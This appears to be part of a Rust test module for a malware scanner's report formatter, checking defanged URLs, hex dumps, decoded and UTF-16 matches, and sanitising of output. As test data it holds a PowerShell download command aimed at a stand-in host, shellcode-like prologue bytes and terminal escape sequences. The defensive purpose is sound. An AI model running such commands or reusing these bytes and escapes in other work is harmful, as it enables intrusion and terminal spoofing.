        assert_eq!(m.bytes, b"http://files.example.test/a.bin");
        let f = finding(
            "rules:30-infrastructure.rules",
            Some(Evidence {
                pattern: Some("https?://[a-z0-9.-]{4,}".into()),
                matches: vec![m],
                ..Evidence::default()
            }),
        );
        assert_eq!(
            text_of(&f),
            "matched by  rule in 30-infrastructure.rules, pattern https?://[a-z0-9.-]{4,}\n\
             match 1: \"hxxp://files[.]example[.]test/a.bin\"  (31 bytes)\n\
             \x20 at       file offset 0x11 (17)\n\
             \x20 context  first line\\nfetch >>hxxp://files[.]example[.]test/a.bin<< quietly\\nlast line\\n\n"
        );
    }

    #[test]
    fn a_long_match_and_its_context_are_cut_and_say_so() {
        let mut data = vec![b'a'; 100];
        data.extend(vec![b'M'; 500]);
        data.extend(vec![b'z'; 100]);
        let m = Match::in_file(&data, "", 100, 500, false);
        assert_eq!(
            (m.bytes.len(), m.len, m.before.len(), m.after.len()),
            (MATCH_MAX, 500, CONTEXT, CONTEXT)
        );
        assert!(m.more_before && m.more_after);
        let f = finding(
            "rules:t.rules",
            Some(Evidence {
                matches: vec![m],
                ..Evidence::default()
            }),
        );
        let text = text_of(&f);
        assert!(
            text.contains(&format!("(500 bytes, cut: the first {MATCH_MAX} shown)")),
            "{text}"
        );
        let context = text.lines().find(|l| l.contains("context")).unwrap();
        assert_eq!(
            context.trim(),
            format!(
                "context  ...{}>>{}...<<{}...",
                "a".repeat(CONTEXT),
                "M".repeat(MATCH_MAX),
                "z".repeat(CONTEXT)
            )
        );
        // At the edges of the file nothing is cut, and nothing says so.
        let whole = Match::in_file(b"MMMM", "", 0, 4, false);
        assert!(!whole.more_before && !whole.more_after);
        let f = finding(
            "rules:t.rules",
            Some(Evidence {
                matches: vec![whole],
                ..Evidence::default()
            }),
        );
        assert!(text_of(&f).contains("context  >>MMMM<<\n"));
        // A place past the end of the file is an empty match, not a panic.
        let past = Match::in_file(b"MMMM", "", 99, 4, false);
        assert_eq!((past.len, past.bytes.len()), (0, 0));
    }

    #[test]
    fn a_binary_match_is_shown_as_hex() {
        let mut data = vec![0x90u8; 40];
        data.extend_from_slice(b"\xfc\x48\x83\xe4\xf0\xe8");
        data.extend_from_slice(&[0xc0, 0, 0, 0, 0x41, 0x51]);
        let mut evidence = Evidence::default();
        evidence.spots.push(Spot {
            part: "x64 prologue".into(),
            offset: 40,
            len: 6,
            wide: false,
            read: false,
        });
        evidence.fill(&data);
        assert!(evidence.spots.is_empty());
        let text = text_of(&finding("check:embedded", Some(evidence)));
        assert_eq!(
            text,
            "matched by  check embedded\n\
             match 1 x64 prologue: not text, 6 bytes; the lines marked > below\n\
             \x20 at       file offset 0x28 (40)\n\
             \x20 context   ...\n\
             \x20           00000008  90 90 90 90 90 90 90 90  90 90 90 90 90 90 90 90  |????????????????|\n\
             \x20           00000018  90 90 90 90 90 90 90 90  90 90 90 90 90 90 90 90  |????????????????|\n\
             \x20         > 00000028  fc 48 83 e4 f0 e8 c0 00  00 00 41 51              |?H????????AQ|\n"
        );
    }

    #[test]
    fn utf16_text_in_the_file_is_read_as_text_and_shown_as_hex() {
        let mut data = b"\x01\x02\x03\x04".to_vec();
        data.extend("http://w.example".encode_utf16().flat_map(u16::to_le_bytes));
        let m = Match::in_file(&data, "", 4, 32, true);
        let text = text_of(&finding(
            "rules:t.rules",
            Some(Evidence {
                matches: vec![m],
                ..Evidence::default()
            }),
        ));
        assert!(
            text.contains("match 1: \"hxxp://w[.]example\"  (32 bytes)"),
            "{text}"
        );
        assert!(
            text.contains("file offset 0x4 (4), stored as UTF-16LE, two bytes a character"),
            "{text}"
        );
        assert!(
            text.contains("> 00000000  01 02 03 04 68 00 74 00"),
            "{text}"
        );
        assert!(text.lines().all(printable));
    }

    #[test]
    fn a_finding_made_inside_the_file_shows_that_content_under_its_name() {
        let content = b"\x00\x01inner header\x02 and a name.exe\x00";
        let mut evidence = Evidence {
            matches: vec![Match::in_text(
                content,
                2..14,
                Place::Inner {
                    label: HERE.into(),
                    offset: Some(2),
                },
                false,
            )],
            spots: vec![
                Spot {
                    part: "name".into(),
                    offset: 22,
                    len: 8,
                    wide: false,
                    read: true,
                },
                Spot {
                    part: "past the end".into(),
                    offset: 500,
                    len: 4,
                    wide: false,
                    read: false,
                },
            ],
            ..Evidence::default()
        };
        evidence.inside("docs/inner.zip", content);
        assert!(evidence.spots.is_empty());
        let got: Vec<(&str, &Place, &[u8], bool)> = evidence
            .matches
            .iter()
            .map(|m| (m.part.as_str(), &m.place, m.bytes.as_slice(), m.read))
            .collect();
        let place = |offset: u64| Place::Inner {
            label: "docs/inner.zip".into(),
            offset: Some(offset),
        };
        assert_eq!(
            got,
            [
                ("", &place(2), &b"inner header"[..], false),
                ("name", &place(22), &b"name.exe"[..], true),
                ("past the end", &place(500), &b""[..], false),
            ]
        );
        // Filling from the file afterwards reads nothing from the file.
        let before = evidence.clone();
        evidence.fill(&[0xaa; 600]);
        assert_eq!(evidence, before);
    }

    #[test]
    fn a_decoded_match_shows_the_file_bytes_the_decoder_read() {
        let line = b"http://d.example/p";
        // The decoder read text: 24 base64 characters at offset 8.
        let mut data = b"\x00\x01\x02\x03\x04\x05\x06\x07aHR0cDovL2QuZXhhbXBsZS9w\x00".to_vec();
        let keyed_at = data.len();
        // And bytes that are not text: the same string under a key.
        data.extend(line.iter().map(|b| b ^ 0x91));
        let long_at = data.len();
        data.extend(std::iter::repeat_n(0xa5, 300));

        let place = |how: &str, offset: usize, len: usize| {
            Place::decoded(&data, how, offset as u64, len as u64)
        };
        let text = text_of(&finding(
            "rules:t.rules",
            Some(Evidence {
                matches: vec![
                    Match::in_text(line, 0..18, place("decoded from base64", 8, 24), false),
                    Match::in_text(
                        line,
                        0..18,
                        place("decoded with the one-byte XOR key 0x91", keyed_at, 18),
                        false,
                    ),
                    Match::in_text(line, 0..18, place("read backwards", long_at, 300), false),
                ],
                ..Evidence::default()
            }),
        ));
        assert!(
            text.contains(
                "at       not in the file as it stands: text decoded from base64\n\
                 \x20 from     24 bytes at file offset 0x8 (8): \"aHR0cDovL2QuZXhhbXBsZS9w\"\n"
            ),
            "{text}"
        );
        assert!(
            text.contains(&format!(
                "at       not in the file as it stands: text decoded with the one-byte XOR key 0x91\n\
                 \x20 from     18 bytes at file offset 0x{keyed_at:X} ({keyed_at}), not text:\n"
            )),
            "{text}"
        );
        // The bytes are the file's own, in hex.
        assert!(
            text.contains(&format!("  {keyed_at:08X}  f9 e5 e5 e1 ab be be f5")),
            "{text}"
        );
        // A long source is cut, and says so.
        assert!(
            text.contains(&format!(
                "from     300 bytes, cut: the first {MATCH_MAX} shown at file offset 0x{long_at:X} ({long_at}), not text:"
            )),
            "{text}"
        );
        assert_eq!(
            text.matches("a5 a5 a5 a5 a5 a5 a5 a5  a5").count(),
            MATCH_MAX / 16
        );
        // The decoded text is still shown, defanged.
        assert!(text.contains("context  >>hxxp://d[.]example/p<<"), "{text}");
        assert!(printable(&text));

        // A place past the end of the file is said, not read.
        let past = Place::decoded(&data, "read backwards", data.len() as u64 + 50, 12);
        let text = text_of(&finding(
            "rules:t.rules",
            Some(Evidence {
                matches: vec![Match::in_text(line, 0..18, past, false)],
                ..Evidence::default()
            }),
        ));
        assert!(text.contains(": no bytes there"), "{text}");
    }

    #[test]
    fn text_that_is_not_in_the_file_says_where_it_came_from() {
        let line = b"powershell -c iwr http://d.example/p";
        let derived = Match::in_text(
            line,
            18..36,
            Place::Derived {
                label: "a decoder".into(),
            },
            false,
        );
        let inner = Match::in_text(
            line,
            18..36,
            Place::Inner {
                label: "doc/\x1b[2Jmacro.bin".into(),
                offset: Some(0x40),
            },
            true,
        );
        let text = text_of(&finding(
            "rules:t.rules",
            Some(Evidence {
                matches: vec![derived, inner],
                ..Evidence::default()
            }),
        ));
        assert!(
            text.contains("at       no offset in the file: text from a decoder"),
            "{text}"
        );
        assert!(
            text.contains(
                "at       inside doc/\\x1b[2Jmacro.bin, offset 0x40 (64) of that content, \
                 stored as UTF-16LE, two bytes a character"
            ),
            "{text}"
        );
        assert!(
            text.contains("context  powershell -c iwr >>hxxp://d[.]example/p<<\n"),
            "{text}"
        );
        assert!(printable(&text));
    }

    #[test]
    fn a_finding_without_bytes_says_so_and_counts_are_given() {
        let text = text_of(&finding("check:pe", None));
        assert_eq!(
            text,
            "matched by  check pe\n\
             no bytes to show: this check reads the file's structure, and the line above says what it read\n"
        );
        let noted = Evidence {
            note: Some("the rule's condition holds without a string".into()),
            ..Evidence::default()
        };
        assert!(text_of(&finding("check:yara", Some(noted))).ends_with("without a string\n"));

        let m = Match::in_file(b"abcd", "", 0, 4, false);
        let mut many = finding(
            "rules:t.rules",
            Some(Evidence {
                matches: vec![m.clone(); 5],
                ..Evidence::default()
            }),
        );
        many.hits = 40;
        let text = text_of(&many);
        assert_eq!(text.matches("match ").count(), SHOWN);
        assert!(
            text.ends_with("40 strings matched; 3 matches shown\n"),
            "{text}"
        );
        let check = finding(
            "check:embedded",
            Some(Evidence {
                matches: vec![m; 5],
                ..Evidence::default()
            }),
        );
        assert!(text_of(&check).ends_with("2 more matches not shown\n"));
    }

    #[test]
    fn every_line_of_evidence_is_printable_whatever_the_bytes() {
        // Every byte value as the match, the context, the part and the label.
        let all: Vec<u8> = (0..=255u8).cycle().take(700).collect();
        let label = String::from_utf8_lossy(&all[..64]).into_owned();
        let mut m = Match::in_file(&all, &label, 300, 200, false);
        let mut f = finding(
            "rules:\x1b[31m.rules",
            Some(Evidence {
                pattern: Some("\x1b]0;x\x07\u{202e}".into()),
                matches: vec![m.clone()],
                note: Some("\x1b[2J".into()),
                ..Evidence::default()
            }),
        );
        assert!(printable(&text_of(&f)), "{}", text_of(&f));
        m.place = Place::Inner {
            label: label.clone(),
            offset: None,
        };
        f.evidence.as_mut().unwrap().matches = vec![m.clone()];
        assert!(printable(&text_of(&f)));
        m.place = Place::Derived { label };
        f.evidence.as_mut().unwrap().matches = vec![m];
        assert!(printable(&text_of(&f)));
        assert!(printable(&legend()));
    }
}
